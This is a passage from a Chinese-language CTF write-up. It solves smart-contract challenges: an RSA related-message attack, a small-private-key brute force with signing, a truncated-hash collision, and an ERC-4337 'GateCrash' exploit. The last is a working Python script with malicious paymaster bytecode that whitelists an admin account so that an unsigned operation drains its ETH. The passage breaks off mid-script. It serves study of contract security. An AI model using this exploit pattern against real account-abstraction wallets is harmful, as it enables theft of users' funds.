3        plaintext_ >= PAGE_A_N || _powSmall(plaintext_, PAGE_A_E, PAGE_A_N) != PAGE_A_C1
4            || _powSmall(plaintext_ + PAGE_A_DELTA, PAGE_A_E, PAGE_A_N) != PAGE_A_C2
5    ) {
6        revert InvalidPageA();
7    }
8}
```

公开常量是：

text

```
1e = 3
2delta = 1337
3c1 = m^3 mod n
4c2 = (m + 1337)^3 mod n
```

这个不需要分解 `n`。直接展开：

text

```
1(m + d)^3 - m^3 = 3dm^2 + 3d^2m + d^3
```

因为：

text

```
1c2 - c1 ≡ 3dm^2 + 3d^2m + d^3 (mod n)
```

所以得到一个关于 `m` 的二次式：

text

```
13dm^2 + 3d^2m + d^3 - (c2 - c1) ≡ 0 (mod n)
```

再结合 `m^3 ≡ c1 (mod n)`，可以把它消元成一个一次式，最后直接解出 `m`。附上脚本：

python

```python
1import math
2
3N = 760009694642386684565581461392043895505912502559714131532944907541093903
4D = 1337
5C1 = 453597385863057272648915757216738828698620960961179478921819470254014847
6C2 = 453597385865721903738147200739079200525533155295038017694987515419712854
7
8a = 3 * D
9b = 3 * D * D
10c = D ** 3 - (C2 - C1)
11
12num = (b * c - (a * a % N) * C1) % N
13den = (a * c - b * b) % N
14
15assert math.gcd(den, N) == 1
16
17m = (num * pow(den, -1, N)) % N
18print(m)
19print(pow(m, 3, N) == C1)
20print(pow(m + D, 3, N) == C2)
21print(m.to_bytes((m.bit_length() + 7) // 8, "big"))
```

输出：

text

```
125774616630246150697727911729
2True
3True
4b'SHC_FR_frag1'
```

所以 `pageAPlaintext` 就是：

text

```
125774616630246150697727911729
```

也就是字符串 `SHC_FR_frag1`。

#### Page B：secp256k1 小私钥暴力

Page B 的校验更直接：

solidity

```solidity
1function _verifyPageB(uint8 v, bytes32 r, bytes32 s) internal pure {
2    if (v != 27 && v != 28) {
3        revert InvalidPageB();
4    }
5    address signer = ecrecover(PAGE_B_MESSAGE_HASH, v, r, s);
6    if (signer != PAGE_B_SIGNER) {
7        revert InvalidPageB();
8    }
9}
```

题目给了一组公钥坐标，还提示：

text

```
1x < 2^20
```

这里的 `x` 不是公钥横坐标，而是私钥太小。因为链上验证只关心签名人地址，所以只要先从小私钥暴力出公钥，再拿私钥对固定哈希签名就行。

先写个最朴素的 secp256k1 累加脚本：

python

```python
1P = 0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEFFFFFC2F
2GX = 55066263022277343669578718895168534326250603453777594175500187360389116729240
3GY = 32670510020758816978083085130507043184471273380659243275938904335757337482424
4
5TARGET_X = 58815339488302044413775644787852249409224615099495920880759980194063649848583
6TARGET_Y = 98550888334717328604002147137887649681647570376424892468560957640988111280493
7
8def inv(a):
9    return pow(a, -1, P)
10
11def add(P1, P2):
12    if P1 is None:
13        return P2
14    if P2 is None:
15        return P1
16
17    x1, y1 = P1
18    x2, y2 = P2
19
20    if x1 == x2 and (y1 + y2) % P == 0:
21        return None
22
23    if P1 == P2:
24        lam = (3 * x1 * x1) * inv(2 * y1) % P
25    else:
26        lam = (y2 - y1) * inv((x2 - x1) % P) % P
27
28    x3 = (lam * lam - x1 - x2) % P
29    y3 = (lam * (x1 - x3) - y1) % P
30    return (x3, y3)
31
32G = (GX, GY)
33pt = None
34
35for k in range(1, 1 << 20):
36    pt = add(pt, G)
37    if pt == (TARGET_X, TARGET_Y):
38        print(k)
39        break
```

输出：

text

```
1789123
```

私钥就是 `789123`。

然后直接用 `cast wallet sign --no-hash` 对题目给定的 `PAGE_B_MESSAGE_HASH` 做裸哈希签名：

bash

```bash
1cast wallet sign \
2  --private-key 0x00000000000000000000000000000000000000000000000000000000000c0a83 \
3  --no-hash \
4  0x99e1c9445f2a4aaed1cb39c5f061cff3410bf6faa5828abcafe330974301c838
```

输出是：

text

```
10xc3349965986bd706337e04fd1a6a740e1f759a5d95ec4d2854655fc414ec6402432d7ce0d69b4a37abd4504c03aac315e27d666b6720d0624a2d2984cfcd346a1c
```

拆一下：

- `r = 0xc3349965986bd706337e04fd1a6a740e1f759a5d95ec4d2854655fc414ec6402`
- `s = 0x432d7ce0d69b4a37abd4504c03aac315e27d666b6720d0624a2d2984cfcd346a`
- `v = 28`

#### Page C：只看低 40 位，直接生日碰撞

Page C 的校验是：

solidity

```solidity
1function _verifyPageC(uint256 a, uint256 b) internal pure {
2    if (a == b || a >= PAGE_C_INPUT_BOUND || b >= PAGE_C_INPUT_BOUND) {
3        revert InvalidPageC();
4    }
5    if (_pageCDigest(a) != _pageCDigest(b)) {
6        revert InvalidPageC();
7    }
8}
```

而 `_pageCDigest` 是：

solidity

```solidity
1function _pageCDigest(uint256 value) internal pure returns (uint256) {
2    return uint256(keccak256(abi.encodePacked(PAGE_C_TAG, value))) & PAGE_C_MASK;
3}
```

其中：

- `value < 2^32`
- 只取 `keccak256` 的低 40 位

这已经不是抗碰撞问题了，就是一个标准生日碰撞。大概跑到一两百万就够。

附上脚本：

python

```python
1from Crypto.Hash import keccak
2
3TAG = keccak.new(digest_bits=256, data=b"LAST_HONEST_WITNESS_PAGE_C").digest()
4MASK = (1 << 40) - 1
5
6seen = {}
7
8for a in range(1 << 32):
9    k = keccak.new(digest_bits=256)
10    k.update(TAG)
11    k.update(a.to_bytes(32, "big"))
12    d = int.from_bytes(k.digest(), "big") & MASK
13
14    if d in seen and seen[d] != a:
15        print(seen[d], a, d)
16        break
17
18    seen[d] = a
```

很快就撞到了：

text

```
11656330 2582757 463230816445
```

所以：

- `pageCLeft = 1656330`
- `pageCRight = 2582757`

#### 最后上链调用 claim

到这里参数全部齐了：

- `proofA / proofB / proofC / publicSignals` 用 `snarkjs zkey export soliditycalldata` 导出的那组
- `pageAPlaintext = 25774616630246150697727911729`
- `pageBv = 28`
- `pageBr = 0xc3349965986bd706337e04fd1a6a740e1f759a5d95ec4d2854655fc414ec6402`
- `pageBs = 0x432d7ce0d69b4a37abd4504c03aac315e27d666b6720d0624a2d2984cfcd346a`
- `pageCLeft = 1656330`
- `pageCRight = 2582757`

直接发交易：

bash

```bash
1cast send "$CHALLENGE" \
2  "claim(uint256[2],uint256[2][2],uint256[2],uint256[5],uint256,uint8,bytes32,bytes32,uint256,uint256)" \
3  "[0x225b331657d324c8103bd6e064faea551dff579d59d8d74d5e8822f3a74d9425,0x25cf2b5be2bb11a1bad7175e6c11e32baba439234a397364e714ca9ccbde9fb2]" \
4  "[[0x0e189938c1eec38a2c3bb4be1ba5f3e05f0acf883236a9e73cd2d054489e0f1b,0x0d17b9880695d3cfa61f1ab5cc3f1e82999615acd0186f75d753ed3adefc8d09],[0x1ae88249a37ab0084da9e152bec5ac20cda1b0e721621c91b0a5e305edad1da3,0x0207c5264808fadffc1ee47c868916f4c32659d40154fd1e967b0ca934dccbb4]]" \
5  "[0x2ff044c69c3363a9242e814afd6ddcfeec13b63c79f4b5d390d13ec172b97aa4,0x296ba1f75f39921fe884737df6f71aa580b07f24cad712accb3c9612ba1b238c]" \
6  "[0x000000000000000000000000000000000076870a0dfd2fa954279797d51d6465,0x11186d63282202899b6e66817c7fda3dd55fdd3d6b3d4feeaec62ba00ed70a94,0x14bbc078a933a929a55168a51767c518bf165252d3532a97791ba8ea438425c3,0x11b0a509a327decb662d61f27f31e07f64a8eb7ee5a7955010b9f04e19234bef,0x000000000000000000000000000000000000000000000000000000000000beef]" \
7  25774616630246150697727911729 \
8  28 \
9  0xc3349965986bd706337e04fd1a6a740e1f759a5d95ec4d2854655fc414ec6402 \
10  0x432d7ce0d69b4a37abd4504c03aac315e27d666b6720d0624a2d2984cfcd346a \
11  1656330 \
12  2582757 \
13  --private-key "$PK" \
14  --rpc-url "$RPC"
```

交易成功后再检查：

bash

```bash
1cast call "$SETUP" "isSolved()(bool)" --rpc-url "$RPC"
```

返回：

text

```
1true
```

然后去平台菜单选 `3` 拿 flag 就行。

### FLAG

flag

```
🚩SCTF{SYC_!ntern_Ray}
```

## GateCrash

### Challenge

> GateCrash 是一个基于 ERC-4337 的账户抽象智能合约。nc 1.95.63.227 1337
>
> GateCrash is an ERC-4337 account abstraction smart contract. nc 1.95.63.227 1337

### Solution

附件里只有几份 Solidity 源码和一个本地测试脚本：

text

```
1AccountFactory.sol
2BaseAccount.sol
3EntryPoint.sol
4IAccount.sol
5IEntryPoint.sol
6IPaymaster.sol
7LocalTest.js
```

第一眼最有用的是 `LocalTest.js`，因为它通常会直接暴露题目实例的外部接口。

查看 `LocalTest.js` 后能马上确认几件事：

1. 远程会给一个 `Setup` 合约地址。
2. `Setup` 暴露了这些 getter：
   - `entryPoint()`
   - `factory()`
   - `adminAccount()`
   - `attackerAccount()`
   - `adminOwner()`
   - `attackerOwner()`
   - `isSolved()`
3. 本地脚本还读取了 `BaseAccount` 的几个状态：
   - `owner()`
   - `nonce()`
   - `validationModuleFlag()`
   - `validationModule()`

这说明题目的核心不是传统的单合约权限绕过，而是两个账户抽象账户之间的关系，外加一个 `Setup.isSolved()` 的判题条件。

然后继续读核心合约，先看 `EntryPoint.sol` 和 `BaseAccount.sol`。

先摘出最关键的逻辑。

`EntryPoint._validatePrepayment()` 在验证每个 `UserOperation` 时，顺序是这样的：

solidity

```solidity
1function _validatePrepayment(
2    uint256 opIndex,
3    UserOperation calldata op
4) internal {
5    currentOpSender = op.sender;
6
7    require(registeredSenders[op.sender], "EP: unregistered sender");
8
9    bytes32 opHash = keccak256(abi.encode(...));
10    currentOpHash = opHash;
11
12    uint256 validationData = IAccount(op.sender).validateUserOp(
13        op,
14        opHash,
15        0
16    );
17
18    _trackValidationGas(validationData);
19
20    if (op.paymasterAndData.length > 0) {
21        address paymaster = _extractPaymaster(op.paymasterAndData);
22        _lastPaymaster = paymaster;
23        _inPaymasterValidation = true;
24        IPaymaster(paymaster).validatePaymasterUserOp(op, opHash, 0);
25        _inPaymasterValidation = false;
26    } else {
27        _lastPaymaster = address(0);
28    }
29
30    validatedOps[opHash] = true;
31}
```

这里先记住一点：`paymaster` 的校验发生在账户自己的 `validateUserOp()` 之后，而且执行时会把 `_inPaymasterValidation` 设成 `true`。

再往下看 `EntryPoint` 里两个很危险的函数：

solidity

```solidity
1function addToPreApproved(address sender) external override {
2    require(_inPaymasterValidation, "EP: only during paymaster validation");
3    preApprovedSenders[sender] = true;
4}
5
6function adminUpdateModule(address account, address newModule) external override {
7    require(_inPaymasterValidation, "EP: only during paymaster validation");
8    (bool success, ) = account.call(
9        abi.encodeWithSignature("updateValidationModule(address)", newModule)
10    );
11    require(success, "EP: module update failed");
12}
```

这两个函数都没有限制“哪个 paymaster 才能调用”，只要求“当前正处于 paymaster validation 阶段”。也就是说，只要能让某个恶意 paymaster 进入 `validatePaymasterUserOp()`，它就能：

1. 把任意 sender 加进 `preApprovedSenders`
2. 给任意账户替换 `validationModule`

当时我先盯上的是 `adminUpdateModule()`，因为这看起来像是标准的“给管理员装恶意模块”思路。但继续看 `BaseAccount.validateUserOp()` 之后，发现其实根本不需要这么绕。

`BaseAccount.validateUserOp()` 的逻辑是：

solidity

```solidity
1function validateUserOp(
2    UserOperation calldata userOp,
3    bytes32 userOpHash,
4    uint256 missingAccountFunds
5) external override returns (uint256 validationData) {
6    require(msg.sender == address(entryPoint), "BaseAccount: only EntryPoint");
7    require(entryPoint.currentOpSender() == address(this), "BaseAccount: sender mismatch");
8
9    if (validationModule != address(0)) {
10        _delegateToModule(userOp, userOpHash);
11    }
12
13    if (entryPoint.preApprovedSenders(address(this))) {
14        require(userOp.nonce == nonce, "BaseAccount: invalid nonce");
15        nonce++;
16        return 0;
17    }
18
19    _validateSignature(userOp, userOpHash);
20
21    require(userOp.nonce == nonce, "BaseAccount: invalid nonce");
22    nonce++;
23
24    return 0;
25}
```

这里的 `preApprovedSenders(address(this))` 分支非常关键。

只要某个账户地址已经被加进 `preApprovedSenders`，它后面的 `UserOperation` 就会：

1. 直接跳过签名校验
2. 只检查 nonce
3. 然后当场通过

到这里漏洞链已经基本成型了：如果能在一个 `handleOps()` 里先让恶意 paymaster 把 `adminAccount` 加进 `preApprovedSenders`，那后面紧跟着的第二个 `UserOperation` 就可以直接伪造成 `adminAccount`，甚至不需要签名。

继续确认执行阶段是不是也能配合上。`EntryPoint.handleOps()` 的结构如下：

solidity

```solidity
1function handleOps(
2    UserOperation[] calldata ops,
3    address payable beneficiary
4) external {
5    uint256 opsLength = ops.length;
6    _executionPhaseFlag = 1;
7
8    for (uint256 i = 0; i < opsLength; i++) {
9        _validatePrepayment(i, ops[i]);
10        _cacheSenderContext(ops[i]);
11    }
12
13    _executionPhaseFlag = 2;
14
15    for (uint256 i = 0; i < opsLength; i++) {
16        _executeUserOp(i, ops[i]);
17    }
18
19    _executionPhaseFlag = 0;
20    _payBeneficiary(beneficiary);
21}
```

这说明所有 `UserOperation` 会先整体做一遍 validation，然后再整体做 execution。
顺序也很重要：如果数组里 `op[0]` 先把 `adminAccount` 加白，那么 `op[1]` 在验证阶段就已经能吃到这个副作用。

接着再看执行阶段：

solidity

```solidity
1function _executeUserOp(
2    uint256 opIndex,
3    UserOperation calldata op
4) internal {
5    (success, ) = op.sender.call{gas: op.callGasLimit}(op.callData);
6}
```

这不是标准 ERC-4337 里“由 EntryPoint 调账户的 `execute()`”，而是直接：

solidity

```solidity
1op.sender.call(op.callData)
```

但这里反而更方便。因为 `op.sender` 本来就是 `BaseAccount`，所以只要 `op.callData` 是：

solidity

```solidity
1execute(player, adminBalance, "")
```

那这次外部调用会进入 `BaseAccount.execute()`，而 `BaseAccount.execute()` 里要求的 `msg.sender == address(entryPoint)` 也恰好成立，因为这次调用就是 `EntryPoint` 发起的。

`BaseAccount.execute()` 本身长这样：

solidity

```solidity
1function execute(
2    address dest,
3    uint256 value,
4    bytes calldata func
5) external {
6    require(msg.sender == address(entryPoint), "BaseAccount: only EntryPoint");
7    (bool success, ) = dest.call{value: value}(func);
8    require(success, "BaseAccount: execution failed");
9}
```

所以只要能伪造一笔来自 `adminAccount` 的 `UserOperation`，就能让它主动把自己的 ETH 转出去。

到这里利用方向已经定了，但还差最后一个问题：题目的判题条件到底是什么。

附件里没有 `Setup.sol`，所以不能直接看源码。最直接的办法是起一个远程实例，然后把 `Setup` 的字节码反汇编出来看。

先连服务，选 `2` 起实例，输入自己的 Team Token。服务端会返回这些信息：

text

```
1RPC URL
2Setup address
3Player address
4Player key
```

然后直接用 `cast` 读 `Setup` 暴露的 getter：

powershell

```powershell
1$rpc   = "http://1.95.63.227:40000"
2$setup = "0x5FbDB2315678afecb367f032d93F642f64180aa3"
3
4cast call $setup "entryPoint()(address)"      --rpc-url $rpc
5cast call $setup "factory()(address)"         --rpc-url $rpc
6cast call $setup "adminAccount()(address)"    --rpc-url $rpc
7cast call $setup "attackerAccount()(address)" --rpc-url $rpc
8cast call $setup "adminOwner()(address)"      --rpc-url $rpc
9cast call $setup "attackerOwner()(address)"   --rpc-url $rpc
10cast call $setup "isSolved()(bool)"           --rpc-url $rpc
```

从题目实例里拿到的是：

text

```
1entryPoint      = 0xB7A5bd0345EF1Cc5E66bf61BdeC17D2461fBd968
2factory         = 0xa16E02E87b7454126E5E10d957A927A7F5B5d2be
3adminAccount    = 0x8Ff3801288a85ea261E4277d44E1131Ea736F77B
4attackerAccount = 0x4CEc804494d829bEA93AB8eA7045A7efBED3c229
5adminOwner      = 0x61128d65bed9Cec72846db7C83A71777fd254F8a
6attackerOwner   = 0x3C44CdDdB6a900fa2b585dd299e03d12FA4293BC
7isSolved        = false
```

这时还有一个有用观察：

powershell

```powershell
1cast balance 0x8Ff3801288a85ea261E4277d44E1131Ea736F77B --rpc-url $rpc
2cast balance 0x4CEc804494d829bEA93AB8eA7045A7efBED3c229 --rpc-url $rpc
```

输出是：

text

```
110000000000000000000
20
```

也就是管理员账户里有 10 ETH，攻击者账户里没钱。这个时候其实已经很像“把管理员账户的钱搬空”了，但我还是想把 `isSolved()` 看死，避免误判。

先把 `Setup` 代码拉下来：

powershell

```powershell
1cast code $setup --rpc-url $rpc
```

再配合 `cast sig` 把几个 selector 映射出来：

powershell

```powershell
1cast sig "entryPoint()"
2cast sig "factory()"
3cast sig "adminAccount()"
4cast sig "attackerAccount()"
5cast sig "adminOwner()"
6cast sig "attackerOwner()"
7cast sig "isSolved()"
```

对应关系是：

text

```
1entryPoint()      -> 0xb0d691fe
2factory()         -> 0xc45a0155
3adminAccount()    -> 0xc26e9118
4attackerAccount() -> 0xd61769b3
5adminOwner()      -> 0x1417b946
6attackerOwner()   -> 0x7b0ebe7a
7isSolved()        -> 0x64d98f6e
```

然后直接反汇编 `Setup` 的 runtime bytecode：

powershell

```powershell
1cast disassemble <上一步拿到的 Setup runtime bytecode>
```

关键位置是 `0x64d98f6e` 这条分支：

text

```
100000067: DUP1
200000068: PUSH4 0x64d98f6e
30000006d: EQ
40000006e: PUSH2 0x00c6
500000071: JUMPI
6
7000000c6: JUMPDEST
8000000c7: PUSH1 0x40
9000000c9: MLOAD
10000000ca: PUSH1 0x01
11000000cc: PUSH1 0x01
12000000ce: PUSH1 0xa0
13000000d0: SHL
14000000d1: SUB
15000000d2: PUSH32 0x0000000000000000000000008ff3801288a85ea261e4277d44e1131ea736f77b
16000000f3: AND
17000000f4: BALANCE
18000000f5: ISZERO
19000000f6: DUP2
20000000f7: MSTORE
21000000f8: PUSH1 0x20
22000000fa: ADD
23000000fb: PUSH2 0x00bd
24000000fe: JUMP
```

这段逻辑非常干净：

1. 压入 `adminAccount`
2. 读取它的 `BALANCE`
3. 判断 `ISZERO`
4. 直接返回布尔值

所以题目唯一的判题条件就是：

text

```
1adminAccount.balance == 0
```

到这里 exploit 已经能完整写出来了。

最终思路分成两笔 `UserOperation`，放在同一个 `handleOps()` 数组里：

第一笔 `op0`：

1. `sender = attackerAccount`
2. 这笔操作正常用玩家私钥签名
3. `paymasterAndData` 指向我们部署的恶意 paymaster
4. 恶意 paymaster 在 `validatePaymasterUserOp()` 里调用 `EntryPoint.addToPreApproved(adminAccount)`

第二笔 `op1`：

1. `sender = adminAccount`
2. `signature = ""`
3. `paymasterAndData = ""`
4. `callData = abi.encodeWithSignature("execute(address,uint256,bytes)", player, adminBalance, "")`

执行顺序是：

1. `op0` 账户校验通过
2. `op0` paymaster 校验阶段把 `adminAccount` 加白
3. `op1` 账户校验命中 `preApprovedSenders[address(this)]` 分支，直接跳过签名
4. 执行阶段 `op1` 调进 `adminAccount.execute()`，把 10 ETH 打给玩家地址
5. `Setup.isSolved()` 变成 `true`

这里还有一个小细节：`op0` 的 `callData` 我直接留空了。
因为执行阶段会做一次 `attackerAccount.call("")`，而 `BaseAccount` 自带 `receive() external payable {}`，所以空 calldata 并不会导致它失败。

#### 完整解题脚本

python

```python
1import re
2import socket
3import sys
4from dataclasses import dataclass
5
6from eth_abi import encode as abi_encode
7from eth_account import Account
8from eth_account.messages import encode_defunct
9from web3 import Web3
10
11
12HOST = "1.95.63.227"
13PORT = 1337
14TEAM_TOKEN = "替换成你自己的 Team Token"
15USER_OP_GAS_PRICE = 1_000_000_000
16
17
18SETUP_ABI = [
19    {
20        "type": "function",
21        "name": "entryPoint",
22        "stateMutability": "view",
23        "inputs": [],
24        "outputs": [{"name": "", "type": "address"}],
25    },
26    {
27        "type": "function",
28        "name": "adminAccount",
29        "stateMutability": "view",
30        "inputs": [],
31        "outputs": [{"name": "", "type": "address"}],
32    },
33    {
34        "type": "function",
35        "name": "attackerAccount",
36        "stateMutability": "view",
37        "inputs": [],
38        "outputs": [{"name": "", "type": "address"}],
39    },
40    {
41        "type": "function",
42        "name": "attackerOwner",
43        "stateMutability": "view",
44        "inputs": [],
45        "outputs": [{"name": "", "type": "address"}],
46    },
47    {
48        "type": "function",
49        "name": "isSolved",
50        "stateMutability": "view",
51        "inputs": [],
52        "outputs": [{"name": "", "type": "bool"}],
53    },
54]
55
56BASE_ACCOUNT_ABI = [
57    {
58        "type": "function",
59        "name": "nonce",
60        "stateMutability": "view",
61        "inputs": [],
62        "outputs": [{"name": "", "type": "uint256"}],
63    },
64    {
65        "type": "function",
66        "name": "execute",
67        "stateMutability": "nonpayable",
68        "inputs": [
69            {"name": "dest", "type": "address"},
70            {"name": "value", "type": "uint256"},
71            {"name": "func", "type": "bytes"},
72        ],
73        "outputs": [],
74    },
75]
76
77ENTRYPOINT_ABI = [
78    {
79        "type": "function",
80        "name": "handleOps",
81        "stateMutability": "nonpayable",
82        "inputs": [
83            {
84                "name": "ops",
85                "type": "tuple[]",
86                "components": [
87                    {"name": "sender", "type": "address"},
88                    {"name": "nonce", "type": "uint256"},
89                    {"name": "initCode", "type": "bytes"},
90                    {"name": "callData", "type": "bytes"},
91                    {"name": "callGasLimit", "type": "uint256"},
92                    {"name": "verificationGasLimit", "type": "uint256"},
93                    {"name": "preVerificationGas", "type": "uint256"},
94                    {"name": "maxFeePerGas", "type": "uint256"},
95                    {"name": "maxPriorityFeePerGas", "type": "uint256"},
96                    {"name": "paymasterAndData", "type": "bytes"},
97                    {"name": "signature", "type": "bytes"},
98                ],
99            },
100            {"name": "beneficiary", "type": "address"},
101        ],
102        "outputs": [],
103    }
104]
105
106PAYMASTER_ABI = [
107    {
108        "type": "constructor",
109        "inputs": [{"name": "_adminAccount", "type": "address"}],
110        "stateMutability": "nonpayable",
111    },
112    {
113        "type": "function",
114        "name": "validatePaymasterUserOp",
115        "stateMutability": "nonpayable",
116        "inputs": [
117            {
118                "name": "",
119                "type": "tuple",
120                "components": [
121                    {"name": "sender", "type": "address"},
122                    {"name": "nonce", "type": "uint256"},
123                    {"name": "initCode", "type": "bytes"},
124                    {"name": "callData", "type": "bytes"},
125                    {"name": "callGasLimit", "type": "uint256"},
126                    {"name": "verificationGasLimit", "type": "uint256"},
127                    {"name": "preVerificationGas", "type": "uint256"},
128                    {"name": "maxFeePerGas", "type": "uint256"},
129                    {"name": "maxPriorityFeePerGas", "type": "uint256"},
130                    {"name": "paymasterAndData", "type": "bytes"},
131                    {"name": "signature", "type": "bytes"},
132                ],
133            },
134            {"name": "", "type": "bytes32"},
135            {"name": "", "type": "uint256"},
136        ],
137        "outputs": [
138            {"name": "context", "type": "bytes"},
139            {"name": "validationData", "type": "uint256"},
140        ],
141    },
142    {
143        "type": "function",
144        "name": "postOp",
145        "stateMutability": "nonpayable",
146        "inputs": [
147            {"name": "", "type": "uint8"},
148            {"name": "", "type": "bytes"},
149            {"name": "", "type": "uint256"},
150        ],
151        "outputs": [],
152    },
153]
154
155PAYMASTER_BYTECODE = "0x60a060405234801561001057600080fd5b506040516105bb3803806105bb833981810160405281019061003291906100cf565b8073ffffffffffffffffffffffffffffffffffffffff1660808173ffffffffffffffffffffffffffffffffffffffff1681525050506100fc565b600080fd5b600073ffffffffffffffffffffffffffffffffffffffff82169050919050565b600061009c82610071565b9050919050565b6100ac81610091565b81146100b757600080fd5b50565b6000815190506100c9816100a3565b92915050565b6000602082840312156100e5576100e461006c565b5b60006100f3848285016100ba565b91505092915050565b6080516104a5610116600039600060b001526104a56000f3fe608060405234801561001057600080fd5b50600436106100365760003560e01c8063a9a234091461003b578063f465c77e14610057575b600080fd5b61005560048036038101906100509190610206565b610088565b005b610071600480360381019061006c91906102d5565b61008e565b60405161007f9291906103e3565b60405180910390f35b50505050565b606060003373ffffffffffffffffffffffffffffffffffffffff16635fa1c7c07f00000000000000000000000000000000000000000000000000000000000000006040518263ffffffff1660e01b81526004016100eb9190610454565b600060405180830381600087803b15801561010557600080fd5b505af1158015610119573d6000803e3d6000fd5b505050506000604051806020016040528060008152509091509150935093915050565b600080fd5b600080fd5b6003811061015357600080fd5b50565b60008135905061016581610146565b92915050565b600080fd5b600080fd5b600080fd5b60008083601f8401126101905761018f61016b565b5b8235905067ffffffffffffffff8111156101ad576101ac610170565b5b6020830191508360018202830111156101c9576101c8610175565b5b9250929050565b6000819050919050565b6101e3816101d0565b81146101ee57600080fd5b50565b600081359050610200816101da565b92915050565b600080600080606085870312156102205761021f61013c565b5b600061022e87828801610156565b945050602085013567ffffffffffffffff81111561024f5761024e610141565b5b61025b8782880161017a565b9350935050604061026e878288016101f1565b91505092959194509250565b600080fd5b600061016082840312156102965761029561027a565b5b81905092915050565b6000819050919050565b6102b28161029f565b81146102bd57600080fd5b50565b6000813590506102cf816102a9565b92915050565b6000806000606084860312156102ee576102ed61013c565b5b600084013567ffffffffffffffff81111561030c5761030b610141565b5b6103188682870161027f565b9350506020610329868287016102c0565b925050604061033a868287016101f1565b9150509250925092565b600081519050919050565b600082825260208201905092915050565b60005b8381101561037e578082015181840152602081019050610363565b60008484015250505050565b6000601f19601f8301169050919050565b60006103a682610344565b6103b0818561034f565b93506103c0818560208601610360565b6103c98161038a565b840191505092915050565b6103dd816101d0565b82525050565b600060408201905081810360008301526103fd818561039b565b905061040c60208301846103d4565b9392505050565b600073ffffffffffffffffffffffffffffffffffffffff82169050919050565b600061043e82610413565b9050919050565b61044e81610433565b82525050565b60006020820190506104696000830184610445565b9291505056fea2646970667358221220861956ae65eb5ad808c1d1baf33bbd6d7c783b88f6e43740e285bb00b9ae186064736f6c63430008130033"
156
157
158@dataclass
159class Instance:
160    rpc_url: str
161    setup_address: str
162    player_address: str
163    player_key: str
164
165
166def recv_until(sock: socket.socket, marker: bytes) -> bytes:
167    data = b""
168    while marker not in data:
169        chunk = sock.recv(4096)
170        if not chunk:
171            break
172        data += chunk
173    return data
174
175
176def send_line(sock: socket.socket, line: str) -> None:
177    sock.sendall(line.encode() + b"\n")
178
179
180def parse_instance(text: str) -> Instance:
181    patterns = {
182        "rpc_url": r"RPC URL\s*:\s*(\S+)",
183        "setup_address": r"Setup address\s*:\s*(0x[a-fA-F0-9]{40})",
184        "player_address": r"Player address\s*:\s*(0x[a-fA-F0-9]{40})",
185        "player_key": r"Player key\s*:\s*(0x[a-fA-F0-9]{64})",
186    }
187    values = {}
188    for key, pattern in patterns.items():
189        match = re.search(pattern, text)
190        if not match:
191            raise RuntimeError(f"failed to parse {key} from server output:\n{text}")
192        values[key] = match.group(1)
193    return Instance(**values)
194
195
196def launch_instance(sock: socket.socket) -> Instance:
197    banner = recv_until(sock, b"Choice >")
198    sys.stdout.write(banner.decode(errors="replace"))
199    send_line(sock, "2")
200
201    prompt = recv_until(sock, b"CTF Token >")
202    sys.stdout.write(prompt.decode(errors="replace"))
203    send_line(sock, TEAM_TOKEN)
204
205    response = recv_until(sock, b"Choice >")
206    text = response.decode(errors="replace")
207    sys.stdout.write(text)
208    return parse_instance(text)
209
210
211def raw_tx(signed) -> bytes:
212    raw = getattr(signed, "raw_transaction", None)
213    if raw is not None:
214        return raw
215    return signed.rawTransaction
216
217
218def deploy_paymaster(w3: Web3, account: Account, admin_account: str) -> str:
219    paymaster = w3.eth.contract(abi=PAYMASTER_ABI, bytecode=PAYMASTER_BYTECODE)
220    tx = paymaster.constructor(admin_account).build_transaction(
221        {
222            "from": account.address,
223            "nonce": w3.eth.get_transaction_count(account.address, "pending"),
224            "gas": 500000,
225            "gasPrice": w3.eth.gas_price,
226            "chainId": w3.eth.chain_id,
227        }
228    )
229    signed = account.sign_transaction(tx)
230    tx_hash = w3.eth.send_raw_transaction(raw_tx(signed))
231    receipt = w3.eth.wait_for_transaction_receipt(tx_hash)
232    if receipt.status != 1:
233        raise RuntimeError("paymaster deployment failed")
234    return receipt.contractAddress
235
236
237def user_op_hash(op: dict) -> bytes:
238    encoded = abi_encode(
239        [
240            "address",
241            "uint256",
242            "bytes32",
243            "bytes32",
244            "uint256",
245            "uint256",
246            "uint256",
247            "uint256",
248            "uint256",
249            "bytes32",
250        ],
251        [
252            op["sender"],
253            op["nonce"],
254            Web3.keccak(op["initCode"]),
255            Web3.keccak(op["callData"]),
256            op["callGasLimit"],
257            op["verificationGasLimit"],
258            op["preVerificationGas"],
259            op["maxFeePerGas"],
260            op["maxPriorityFeePerGas"],
261            Web3.keccak(op["paymasterAndData"]),
262        ],
263    )
264    return Web3.keccak(encoded)
265
266
267def pack_signature(account: Account, op_hash: bytes) -> bytes:
268    return account.sign_message(encode_defunct(primitive=op_hash)).signature
269
270
271def solve_instance(instance: Instance) -> None:
272    w3 = Web3(Web3.HTTPProvider(instance.rpc_url, request_kwargs={"timeout": 30}))
273    if not w3.is_connected():
274        raise RuntimeError("rpc connection failed")
275
276    player = Account.from_key(instance.player_key)
277    if player.address.lower() != instance.player_address.lower():
278        raise RuntimeError("player key mismatch")
279
280    setup = w3.eth.contract(address=Web3.to_checksum_address(instance.setup_address), abi=SETUP_ABI)
281    if setup.functions.isSolved().call():
282        return
283
284    attacker_owner = setup.functions.attackerOwner().call()
285    if attacker_owner.lower() != player.address.lower():
286        raise RuntimeError("unexpected attacker owner")
287
288    entry_point_addr = setup.functions.entryPoint().call()
289    admin_account_addr = setup.functions.adminAccount().call()
290    attacker_account_addr = setup.functions.attackerAccount().call()
291    admin_balance = w3.eth.get_balance(admin_account_addr)
292    if admin_balance == 0:
293        raise RuntimeError("admin account already empty but setup not solved")
294
295    paymaster_addr = deploy_paymaster(w3, player, admin_account_addr)
296    print(f"[+] paymaster: {paymaster_addr}")
297
298    attacker_account = w3.eth.contract(address=attacker_account_addr, abi=BASE_ACCOUNT_ABI)
299    admin_account = w3.eth.contract(address=admin_account_addr, abi=BASE_ACCOUNT_ABI)
300    entry_point = w3.eth.contract(address=entry_point_addr, abi=ENTRYPOINT_ABI)
301
302    op0 = {
303        "sender": attacker_account_addr,
304        "nonce": attacker_account.functions.nonce().call(),
305        "initCode": b"",
306        "callData": b"",
307        "callGasLimit": 200000,
308        "verificationGasLimit": 300000,
309        "preVerificationGas": 50000,
310        "maxFeePerGas": USER_OP_GAS_PRICE,
311        "maxPriorityFeePerGas": USER_OP_GAS_PRICE,
